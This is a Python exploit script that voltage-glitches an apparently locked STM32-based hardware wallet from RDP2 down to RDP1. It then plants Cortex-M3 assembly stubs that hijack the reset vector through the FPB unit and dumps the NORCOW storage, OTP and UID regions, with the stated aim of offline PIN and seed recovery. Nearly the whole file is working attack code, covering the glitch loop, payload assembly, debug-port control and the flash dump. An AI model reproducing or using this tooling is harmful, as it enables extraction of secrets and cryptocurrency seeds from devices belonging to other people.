#!/usr/bin/env python
"""fpb_glitch_dump.py - REAL-CHIP targeted flash dump.

Chain the proven RDP2->RDP1 VCAP glitch (stage-1) with the proven FPB SRAM-stub
flash reader (stage-2) in ONE process that holds the CW throughout, so BOOT0
(tio1) can be toggled without losing the glitched RDP1. We read only the TARGET
regions (NORCOW storage + OTP + UID) needed for offline PIN/seed recovery.

Mechanism (all primitives individually validated 2026-11-15):
  - RDP1 is held with WARM resets only (SYSRESETREQ). Option bytes reload only on
    POR, and the Cortex-M3 FPB is in the system-reset-surviving debug domain, so
    BOTH the RDP1 latch AND an armed FPB persist across warm resets (verified:
    FP_CTRL/COMP values held across many SYSRESETREQ).
  - Arm the FPB ONCE: right after the glitch (FPB cleared by the glitch's POR),
    a SRAM-boot (BOOT0=1) warm reset runs stage1, which remaps the reset vector
    (0x0->SP, 0x4->stage2) and enables the FPB. Once armed, EVERY reset's vector
    fetch is redirected into stage2 - so we never re-run stage1.
  - Per region: set PARAMS(src,nwords); VERIFY FPB still armed (FP_CTRL/COMP);
    then a flash-boot (BOOT0=0) warm reset -> FPB redirects the reset vector into
    stage2, which runs in FLASH-BOOT CONTEXT (where RDP1 permits flash reads) and
    copies the window to SCRATCH; read it back over SWD.

SAFETY (no storage_init / no seed wipe): we NEVER do a flash-boot (BOOT0=0) unless
the FPB register readback confirms the reset vector is remapped into stage2. With
FPB armed, the flash-boot's first vector fetch goes to stage2 before any firmware
instruction executes. BOOT0 rests HIGH (SRAM-boot, firmware-safe) between regions.

Boot pins (this locked chip): BOOT1/PB2 bond DEAD (floats high) -> BOOT0=1 gives
SRAM-boot, BOOT0=0 gives flash-boot. Only tio1=BOOT0 is toggled.

Env: EXT_MIN(19200) EXT_MAX(19450) REPEAT(11) OFF_MS(200) MAXSHOTS(6000)
     REGIONS="name:hexaddr:hexlen,..."  (default: vec_probe, storage, otp, uid)
"""
import os, sys, time, struct, subprocess, tempfile, gc, glob, fcntl
import chipwhisperer as cw
import swd

S1_BASE=0x20000000; REMAP_TBL=0x20000100; PARAMS=0x20001000
S2_DONE=0x20001010; S2_DONE_VAL=0xD09ED09E
S1_DONE=0x20001020; S1_DONE_VAL=0x51A1E001
S2_BASE=0x20001800; SCRATCH=0x20002000
OPTCR=0x40023C14; FP_CTRL=0xE0002000; FP_COMP0=0xE0002008; FP_COMP1=0xE000200C

STAGE1=r'''
 .syntax unified
 .cpu cortex-m3
 .thumb
 .global _start
_start:
 .word 0x20020000
 .word s1+1
s1:
 ldr r0,=0xE0002004
 movs r1,#0x100
 str r1,[r0]
 ldr r0,=0x20000100
 ldr r1,=0x20020000
 str r1,[r0]
 ldr r1,=0x20001801
 str r1,[r0,#4]
 ldr r0,=0xE0002008
 movs r1,#1
 str r1,[r0]
 movs r1,#5
 str r1,[r0,#4]
 ldr r0,=0xE0002000
 movs r1,#3
 str r1,[r0]
 ldr r0,=0x20001020
 ldr r1,=0x51A1E001
 str r1,[r0]
spin1:
 b spin1
 .ltorg
'''
STAGE2=r'''
 .syntax unified
 .cpu cortex-m3
 .thumb
 .global _start
_start:
 ldr r0,=0x20020000
 mov sp,r0
 ldr r0,=0x20001038
 ldr r3,=0x5A5A5A5A
 str r3,[r0]                @ MARK1: stage2 entered
 ldr r4,=0x20001000
 ldr r0,[r4]
 ldr r2,[r4,#4]
 ldr r1,=0x20002000
 ldr r3,[r0]                @ FIRST flash read
 ldr r5,=0x2000103C
 str r3,[r5]                @ MARK2: first flash word (survived the read)
cp:
 ldr r3,[r0]
 str r3,[r1]
 adds r0,r0,#4
 adds r1,r1,#4
 subs r2,r2,#1
 bne cp
 ldr r0,=0x20001010
 ldr r3,=0xD09ED09E
 str r3,[r0]
sp2:
 b sp2
 .ltorg
'''

EXT_MIN=int(os.environ.get('EXT_MIN','19200')); EXT_MAX=int(os.environ.get('EXT_MAX','19450'))
REPEAT=int(os.environ.get('REPEAT','11')); OFF_MS=int(os.environ.get('OFF_MS','200'))
MAXSHOTS=int(os.environ.get('MAXSHOTS','6000'))
HERE=os.path.dirname(os.path.abspath(__file__))
DEFAULT_REGIONS=[('vec_probe',0x08000000,0x100),
                 ('storage',  0x08008000,0x8000),
                 ('otp',      0x1FFF7800,0x210),
                 ('uid',      0x1FFF7A10,0x10)]
if os.environ.get('REGIONS'):
    REGIONS=[(p.split(':')[0],int(p.split(':')[1],16),int(p.split(':')[2],16)) for p in os.environ['REGIONS'].split(',')]
else:
    REGIONS=DEFAULT_REGIONS

def build(src,link):
    d=tempfile.mkdtemp(prefix='fpbg_')
    s,o,e,b=(os.path.join(d,f) for f in ('a.s','a.o','a.elf','a.bin'))
    open(s,'w').write(src)
    subprocess.run(['arm-none-eabi-as','-mcpu=cortex-m3','-mthumb','-o',o,s],check=True)
    subprocess.run(['arm-none-eabi-ld',f'-Ttext={hex(link)}','-e','_start','-o',e,o],check=True)
    subprocess.run(['arm-none-eabi-objcopy','-O','binary',e,b],check=True)
    return open(b,'rb').read()

def usbreset():
    RST=(ord('U')<<8)|20
    for d in glob.glob('/sys/bus/usb/devices/*'):
        try:
            if open(d+'/idVendor').read().strip()=='0483' and open(d+'/idProduct').read().strip()=='3748':
                bb=int(open(d+'/busnum').read()); n=int(open(d+'/devnum').read())
                fd=os.open(f'/dev/bus/usb/{bb:03d}/{n:03d}',os.O_WRONLY); fcntl.ioctl(fd,RST,0); os.close(fd); return
        except OSError: pass

_dev=None
def swd_reopen():
    """release any handle and open a fresh swd.Swd(); usb-reset on repeated failure."""
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); time.sleep(0.25)
    for attempt in range(14):
        try:
            _dev=swd.Swd(); return _dev
        except Exception:
            if attempt in (5,9): usbreset(); time.sleep(1.0)
            else: time.sleep(0.3)
    raise SystemExit('SWD down')

def swd_try():
    """FAST single connection attempt - returns dev or None. At RDP2 the SWD port
    is closed so this fails cleanly (= not landed yet); never raises/usb-resets."""
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); time.sleep(0.03)
    try:
        _dev=swd.Swd(); return _dev
    except Exception:
        _dev=None; return None

def swd_drop():
    """detach the DP (release ST-Link) - REQUIRED before a flash-boot: RDP1 blocks
    flash reads while the debug port is connected, even in flash-boot context."""
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); time.sleep(0.12)

def swd_hard_detach():
    """FULL detach: reset the ST-Link USB so it releases the target debug power-up
    entirely (a closed host handle alone may leave the DP asserted -> flash stays
    blocked even in flash-boot). Costs ~1.2s but guarantees no debug connection."""
    global _dev
    if _dev is not None:
        try: del _dev
        except Exception: pass
        _dev=None
    gc.collect(); usbreset(); time.sleep(1.3)

def rdp_of(): return (_dev.get_mem32(OPTCR)>>8)&0xff
def wblob(base,blob):
    for i in range(0,len(blob),4):
        _dev.set_mem32(base+i, struct.unpack('<I',blob[i:i+4].ljust(4,b'\0'))[0])
def rdblk(addr,nbytes):
    out=bytearray(); off=0
    while off<nbytes:
        c=min(1024,nbytes-off); out+=bytes(_dev.read_mem32(addr+off,c)); off+=c
    return bytes(out)
def sysreset():
    _dev.set_mem32(0xE000EDFC,0); _dev.set_mem32(0xE000EDF0,0xA05F0000); _dev.set_mem32(0xE000ED0C,0x05FA0004)
def fpb_armed():
    return (_dev.get_mem32(FP_CTRL)&1) and (_dev.get_mem32(FP_COMP0)&1) and (_dev.get_mem32(FP_COMP1)&1)

def land_rdp1(scope):
    g=scope.glitch
    for shot in range(1,MAXSHOTS+1):
        ext=EXT_MIN+((shot-1)%(EXT_MAX-EXT_MIN+1))
        scope.io.tio4='high_z'; scope.io.target_pwr=False; time.sleep(OFF_MS/1000.)
        g.ext_offset=ext; scope.arm(); scope.io.target_pwr=True
        try: scope.capture()
        except Exception: pass
        time.sleep(0.03)
        rdp=None; idc=0
        if swd_try() is not None:
            try: rdp=rdp_of(); idc=_dev.get_idcode()
            except Exception: rdp=None
        if rdp==0xff:
            print(f'[+] RDP1 LANDED shot#{shot} ext={ext} ({ext/100:.2f}us) IDCODE=0x{idc:08x}',flush=True)
            swd_reopen()                         # fresh robust handle for the dump phase
            return
        if shot%200==0: usbreset(); time.sleep(0.5)   # periodic USB hygiene during the hunt
        if shot%50==0: print(f'    ...{shot} shots (last ext={ext} rdp={rdp})',flush=True)
    raise SystemExit('did not land RDP1')

def main():
    s1=build(STAGE1,S1_BASE); s2=build(STAGE2,S2_BASE)
    print(f'[+] stubs stage1={len(s1)}B stage2={len(s2)}B | regions: '
          + ', '.join(f'{n}@{a:#x}({l}B)' for n,a,l in REGIONS),flush=True)
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try:
        scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1=True; scope.io.tio2='high_z'; scope.io.tio4='high_z'
    scope.io.target_pwr=True; time.sleep(0.3)
    print(f'[.] glitching RDP2->RDP1 (por, lp rep{REPEAT}, ext {EXT_MIN}-{EXT_MAX}) ...',flush=True)

    land_rdp1(scope)                         # leaves _dev connected, RDP1, FPB CLEARED by the glitch POR

    # stage stubs, then ARM FPB ONCE via a SRAM-boot warm reset (BOOT0 high)
    wblob(S1_BASE,s1); wblob(S2_BASE,s2); _dev.set_mem32(S1_DONE,0); _dev.set_mem32(S2_DONE,0)
    print('[+] staged stage1+stage2; arming FPB via SRAM-boot...',flush=True)
    scope.io.tio1=True; time.sleep(0.01)
    sysreset(); swd_reopen(); time.sleep(0.05)
    s1d=_dev.get_mem32(S1_DONE); ctrl=_dev.get_mem32(FP_CTRL); c0=_dev.get_mem32(FP_COMP0); c1=_dev.get_mem32(FP_COMP1)
    print(f'[+] stage1: S1_DONE=0x{s1d:08x} FP_CTRL=0x{ctrl:08x} C0=0x{c0:08x} C1=0x{c1:08x} RDP=0x{rdp_of():02x}',flush=True)
    if not (s1d==S1_DONE_VAL and fpb_armed() and rdp_of()==0xff):
        print('[!] FPB arming failed - aborting before any flash-boot',flush=True); hold(scope); return
    print('[+] FPB ARMED. reset vector now redirects into stage2.',flush=True)

    os.makedirs(os.path.join(HERE,'dumps'),exist_ok=True)
    for name,addr,length in REGIONS:
        nwords=(length+3)//4
        _dev.set_mem32(PARAMS,addr); _dev.set_mem32(PARAMS+4,nwords); _dev.set_mem32(S2_DONE,0)
        _dev.set_mem32(0x20001038,0); _dev.set_mem32(0x2000103C,0)   # clear stage2 markers
        # GATE: never flash-boot unless FPB confirmed armed
        if not (fpb_armed() and rdp_of()==0xff):
            print(f'[!] {name}: FPB not armed / RDP lost - REFUSING flash-boot. stop.',flush=True); break
        # gated flash-boot: DETACH the DP (drop SWD) so stage2's flash reads are
        # permitted, then HARDWARE NRST into flash-boot. FPB (armed+verified above,
        # survives NRST) redirects the reset vector into stage2 before any firmware
        # instruction - so firmware never runs even though the DP is detached.
        scope.io.tio1=False; time.sleep(0.01)            # BOOT0 low -> flash-boot
        (swd_hard_detach if os.environ.get('HARD_DETACH') else swd_drop)()  # detach debugger
        scope.io.tio4='gpio_low'; time.sleep(0.05); scope.io.tio4='high_z'; time.sleep(0.35)
        scope.io.tio1=True                               # restore firmware-safe default
        swd_reopen()                                     # reattach (RDP1 -> SWD open)
        d2=_dev.get_mem32(S2_DONE)
        # diagnostics: did stage2 enter? did the first flash read survive?
        m1=_dev.get_mem32(0x20001038); m2=_dev.get_mem32(0x2000103C)
        try: dh=_dev.get_mem32(0xE000EDF0)
        except Exception: dh=0
        print(f"    [dbg] MARK1(entered)=0x{m1:08x} MARK2(1st-flash-word)=0x{m2:08x} "
              f"FP_CTRL=0x{_dev.get_mem32(FP_CTRL):08x} DHCSR=0x{dh:08x} S2_DONE=0x{d2:08x}",flush=True)
        if d2!=S2_DONE_VAL:
            print(f'[!] {name} @0x{addr:08x}: stage2 incomplete (S2_DONE=0x{d2:08x}).',flush=True)
            if os.environ.get('DIAG'):
                # re-arm FPB for the next diagnostic region (lockup may have cleared it)
                _dev.set_mem32(S1_DONE,0); scope.io.tio1=True; time.sleep(0.01)
                swd_drop(); scope.io.tio4='gpio_low'; time.sleep(0.05); scope.io.tio4='high_z'; time.sleep(0.3); swd_reopen()
                continue
            break
        data=rdblk(SCRATCH,nwords*4)[:length]
        nonff=sum(1 for b in data if b!=0xFF)
        fp=os.path.join(HERE,'dumps',f'realchip_{name}_{addr:08x}.bin'); open(fp,'wb').write(data)
        print(f'[+] {name} @0x{addr:08x} {length}B  non-FF={nonff}  -> {fp}',flush=True)
        if name=='vec_probe':
            sp,pc=struct.unpack('<II',data[:8]); ok=(0x20000000<=sp<=0x20020000 and 0x08000000<=pc<=0x080fffff)
            print(f'    >>> vectors SP=0x{sp:08x} reset=0x{pc:08x} '
                  + ('= REAL FIRMWARE FLASH (chain works!)' if ok else '= UNEXPECTED'),flush=True)
            if not ok:
                print('    [!] not firmware-shaped - stopping to be safe.',flush=True); break
        if name=='storage':
            i=data.find(b'NRC2'); print(f'    >>> NORCOW NRC2: {"@0x%08x"%(addr+i) if i>=0 else "not found"}',flush=True)
    hold(scope)

def hold(scope):
    scope.io.tio1=True
    print('[.] done. holding power (RDP1 up) - Ctrl-C to release.',flush=True)
    try:
        while True: time.sleep(1)
    except KeyboardInterrupt: pass

if __name__=='__main__':
    main()
